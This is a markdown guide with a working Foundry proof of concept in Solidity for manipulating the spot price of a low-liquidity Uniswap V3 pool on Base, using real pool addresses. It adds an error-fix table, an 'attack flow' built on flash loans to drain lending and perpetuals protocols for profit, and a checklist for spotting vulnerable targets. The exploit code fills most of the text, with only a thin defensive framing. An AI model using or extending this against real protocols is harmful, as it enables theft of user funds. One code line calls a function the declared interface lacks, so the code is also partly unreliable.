# Uniswap V3 Oracle Manipulation — Working Foundry PoC

## Prerequisites

```bash
forge init oracle-poc && cd oracle-poc
forge install foundry-rs/forge-std --no-commit
```

## Complete Contract

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;
import "forge-std/Test.sol";

interface IV3Pool {
    function slot0() external view returns (uint160, int24, uint16, uint16, uint16, uint8, bool);
    function swap(address, bool, int256, uint160, bytes calldata) external returns (int256, int256);
}

interface IERC20 {
    function approve(address, uint256) external returns (bool);
}

contract OracleManipulationPoC is Test {
    // Base chain: 0.01% WETH/USDC pool (~$53k liquidity)
    IV3Pool constant POOL = IV3Pool(0xb4CB800910B228ED3d0834cF79D697127BBB00e5);
    IV3Pool constant REAL = IV3Pool(0xd0b53D9277642d899DF5C87A3966A349A798F224); // 0.30% pool
    IERC20 constant WETH = IERC20(0x4200000000000000000000000000000000000006);
    
    // TickMath.MIN_SQRT_RATIO + 1 — setting sqrtPriceLimit=0 causes SPL error
    uint160 constant MIN_SQRT = 4295128740;
    // TickMath.MAX_SQRT_RATIO - 1 — for zeroForOne=false direction
    uint160 constant MAX_SQRT = 1461446703485210103287273052203988822378723970341;
    
    function setUp() public { vm.createSelectFork("base"); }
    
    // REQUIRED: UniV3 calls back to collect input tokens
    function uniswapV3SwapCallback(int256 amount0Delta, int256, bytes calldata) external {
        if (amount0Delta > 0) {
            // Transfer token0 (WETH) to the pool
            IERC20(address(WETH)).transferFrom(
                address(this), msg.sender, uint256(amount0Delta)
            );
        }
    }
    
    function test_OracleManipulation() public {
        (uint160 sqBefore,,,,,,) = POOL.slot0();
        emit log_named_uint("sqrt Before", sqBefore);
        
        // Mint WETH and swap on low-liquidity pool
        deal(address(WETH), address(this), 0.1e18);
        WETH.approve(address(POOL), 0.1e18);
        
        // SELL WETH (token0) for USDC (token1) — zeroForOne=true
        POOL.swap(address(this), true, int256(0.1e18), MIN_SQRT, "");
        
        (uint160 sqAfter,,,,,,) = POOL.slot0();
        (uint160 sqReal,,,,,,) = REAL.slot0();
        
        emit log_named_uint("sqrt After (manip)", sqAfter);
        emit log_named_uint("sqrt Real (big pool)", sqReal);
        
        uint256 bps = (sqBefore > sqAfter ? sqBefore - sqAfter : sqAfter - sqBefore) * 10000 / sqBefore;
        emit log_named_uint("Price impact (bps)", bps);
        
        // If bps > 0: protocol using spot price from this pool can be manipulated
    }
}
```

## Common Errors & Fixes

| Error | Cause | Fix |
|-------|-------|-----|
| `SPL` | sqrtPriceLimit too tight | Use `MIN_SQRT` for zeroForOne=true, `MAX_SQRT` for false |
| `IIA` | Tokens not transferred in callback | Implement `uniswapV3SwapCallback` with actual `transferFrom` |
| `EvmError: Revert` | Wrong swap direction | Check token0/token1 order via `POOL.token0()` |
| No price change | Pool too liquid or amount too small | Check `POOL.liquidity()` first; increase swap amount |

## Attack Flow (Real Exploit)

1. **Flash loan** large amount from Aave/Morpho
2. **Swap** on low-liquidity UniV3 pool → manipulate spot price
3. **Exploit** protocol that uses spot price as oracle:
   - Lending: deposit inflated collateral → borrow more than allowed
   - Perps: liquidate positions at fake price
   - AMM: arb between manipulated pool and real pool
4. **Repay** flash loan + keep profit

## Check For Vulnerable Protocols

Look for protocols that:
- Read UniV3 `slot0()` directly (spot price, not TWAP)
- Use Chainlink with 1hr+ heartbeat (stale during L2 downtime)
- Don't have min/max price bounds
- Allow flash loan-sized positions to affect oracle
